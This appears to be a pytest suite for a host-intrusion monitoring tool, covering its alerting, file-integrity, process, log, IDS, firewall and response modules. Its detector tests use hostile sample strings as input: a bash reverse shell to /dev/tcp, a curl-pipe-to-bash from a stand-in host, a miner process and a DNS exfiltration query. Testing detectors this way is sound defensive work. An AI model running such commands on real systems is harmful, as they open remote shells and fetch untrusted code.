import os
import subprocess
import sys
import time

import pytest

from sentinel.alerts import Alert, AlertManager
from sentinel.audit import sshd_effective
from sentinel.config import load_config
from sentinel.firewall import generate_nftables
from sentinel.monitors.base import Context
from sentinel.monitors.fim import FileIntegrityMonitor
from sentinel.monitors.ids import Detector, shannon_entropy
from sentinel.monitors.logwatch import LogTail, LogWatcher
from sentinel.monitors.process import ProcessMonitor
from sentinel.response import Responder
from sentinel.threatintel import ThreatIntel, parse_list


@pytest.fixture
def cfg(tmp_path):
    p = tmp_path / "c.yaml"
    p.write_text(f"state_dir: {tmp_path}/state\nalerts: {{console: false}}\n")
    return load_config(str(p))


@pytest.fixture
def ctx(cfg):
    sink = []
    intel = ThreatIntel({})
    c = Context(cfg, lambda a: sink.append(a) or True, intel, Responder(cfg["response"], cfg["state_dir"]))
    c.sink = sink
    return c


def test_alert_dedup_and_severity_filter(cfg):
    am = AlertManager({**cfg["alerts"], "min_severity": "medium"})
    assert not am.emit(Alert("low", "t", "x"))
    assert am.emit(Alert("high", "t", "x", indicators={"ip": "1.2.3.4"}))
    assert not am.emit(Alert("high", "t", "x", indicators={"ip": "1.2.3.4"}))  # deduped
    assert am.emit(Alert("high", "t", "x", indicators={"ip": "5.6.7.8"}))
    with pytest.raises(ValueError):
        Alert("bogus", "t", "x")


def test_threat_intel_parsing_and_cidr():
    ips, nets = parse_list(["# comment", "1.2.3.4", "10.0.0.0/8 ; spamhaus", "bad", "2001:db8::/32", "5.5.5.5/32"])
    assert ips == {"1.2.3.4", "5.5.5.5"} and len(nets) == 2
    ti = ThreatIntel({})
    ti._ips, ti._nets = ips, nets
    assert ti.is_malicious("10.9.8.7") and ti.is_malicious("2001:db8::1") and not ti.is_malicious("8.8.8.8")


def test_fim_detects_create_modify_delete_and_suid(tmp_path, cfg, ctx):
    watch = tmp_path / "watch"
    watch.mkdir()
    (watch / "a.conf").write_text("one")
    (watch / "b.conf").write_text("two")
    fim = FileIntegrityMonitor({**cfg["monitors"]["fim"], "paths": [str(watch)]}, ctx)
    fim.setup()
    (watch / "a.conf").write_text("changed")
    (watch / "b.conf").unlink()
    (watch / "evil").write_text("x")
    os.chmod(watch / "evil", 0o4755)
    alerts = {a.title: a for a in fim.check()}
    assert set(alerts) == {"File created", "File deleted", "File modified"}
    assert alerts["File created"].severity == "critical"  # new SUID
    assert list(fim.check()) == []  # baseline rolled forward


def test_process_analyze(cfg, ctx):
    pm = ProcessMonitor(cfg["monitors"]["process"], ctx)
    rs = pm.analyze({"name": "bash", "exe": "/bin/bash", "cmdline": ["bash", "-i", ">&", "/dev/tcp/1.2.3.4/4444"]})
    assert rs and rs[0][0] == "critical"
    rs = pm.analyze({"name": "xmrig", "exe": "/tmp/xmrig", "cmdline": ["/tmp/xmrig"]})
    assert {t for _, t, _ in rs} == {"Suspicious tool running", "Process executing from temp/world-writable dir"}
    assert pm.analyze({"name": "sshd", "exe": "/usr/sbin/sshd", "cmdline": ["sshd", "-D"]}) == []
    assert pm.analyze({"name": "x", "exe": "/usr/bin/x", "cmdline": ["curl http://e.vil/a.sh | bash"]})


def test_process_monitor_detects_real_tmp_process(tmp_path, cfg, ctx):
    exe = "/tmp/sentinel_test_sleep"
    subprocess.run(["cp", "/bin/sleep", exe], check=True)
    proc = subprocess.Popen([exe, "30"])
    try:
        time.sleep(0.3)
        pm = ProcessMonitor(cfg["monitors"]["process"], ctx)
        alerts = [a for a in pm.check() if a.indicators.get("pid") == proc.pid]
        assert any("temp" in a.title for a in alerts)
    finally:
        proc.kill()
        os.remove(exe)


def test_logwatch_bruteforce_then_success(cfg, ctx):
    lw = LogWatcher(cfg["monitors"]["logwatch"], ctx)
    line = "Nov 27 sshd[1]: Failed password for invalid user admin from 203.0.113.9 port 2222 ssh2"
    out = []
    for i in range(5):
        out += list(lw.process_line(line, now=1000 + i))
    assert len(out) == 1 and out[0].title == "SSH brute force detected" and out[0].indicators["ip"] == "203.0.113.9"
    ok = list(lw.process_line("sshd[1]: Accepted password for admin from 203.0.113.9 port 2 ssh2", now=1010))
    assert ok[0].severity == "critical"
    assert list(lw.process_line("useradd[42]: new user: name=backdoor, UID=1001"))[0].severity == "high"


def test_logtail_follows_rotation(tmp_path):
    f = tmp_path / "auth.log"
    f.write_text("old\n")
    t = LogTail(str(f))
    with open(f, "a") as fh:
        fh.write("new1\n")
    assert t.read() == ["new1\n"]
    f.rename(tmp_path / "auth.log.1")
    f.write_text("rotated\n")
    assert t.read() == ["rotated\n"]


def test_ids_detector():
    d = Detector({"portscan_ports": 10, "portscan_window": 5, "synflood_rate": 50})
    alerts = []
    for port in range(1, 11):
        alerts += d.tcp("198.51.100.7", port, "S", now=100.0 + port * 0.01)
    assert any(a.title == "Port scan detected" for a in alerts)
    flood = []
    for i in range(60):
        flood += d.tcp("198.51.100.8", 80, "S", now=200.0 + i * 0.005)
    assert any(a.title == "SYN flood" for a in flood)
    assert d.tcp("1.1.1.1", 80, "FPU", 1.0)[0].title == "Stealth XMAS scan packet"
    assert d.arp("192.168.1.1", "aa:aa:aa:aa:aa:aa") == []
    assert d.arp("192.168.1.1", "bb:bb:bb:bb:bb:bb")[0].severity == "critical"
    assert d.dns("10.0.0.2", "www.google.com.") == []
    assert d.dns("10.0.0.2", "aGVsbG8gd29ybGQgdGhpcyBpcyBleGZpbA9xZ3.evil-c2.com.")
    assert shannon_entropy("aaaa") == 0.0


def test_responder_dry_run_and_whitelist(cfg):
    r = Responder({**cfg["response"], "enabled": True, "dry_run": True,
                   "whitelist": ["10.0.0.0/8"]}, cfg["state_dir"])
    assert not r.block_ip("127.0.0.1") and not r.block_ip("10.1.2.3") and not r.block_ip("not-an-ip")
    assert r.block_ip("203.0.113.50")
    assert r.list_blocks() == {}  # dry-run doesn't persist
    r.handle(Alert("high", "t", "x", indicators={"ip": "203.0.113.51"}))  # no exception


def test_sshd_parse_first_wins():
    o = sshd_effective("PermitRootLogin no\nPermitRootLogin yes\n# PasswordAuthentication no\nMatch User x\n"
                       "PasswordAuthentication no\n")
    assert o["permitrootlogin"] == "no" and "passwordauthentication" not in o


def test_firewall_ruleset_valid_shape():
    rules = generate_nftables([22, 443, 80], [51820], trusted=["192.168.1.0/24"])
    assert "policy drop" in rules and "tcp dport { 80, 443 }" in rules and "udp dport { 51820 }" in rules
    assert "@ssh_abusers" in rules and rules.count("{") == rules.count("}")


def test_cli_smoke(tmp_path):
    env = {**os.environ, "HOME": str(tmp_path)}
    for args in (["audit", "--json"], ["firewall", "--tcp", "22", "443"], ["block", "list"], ["alerts"]):
        r = subprocess.run([sys.executable, "-m", "sentinel", *args], capture_output=True, text=True, env=env)
        assert r.returncode in (0, 1), (args, r.stderr)
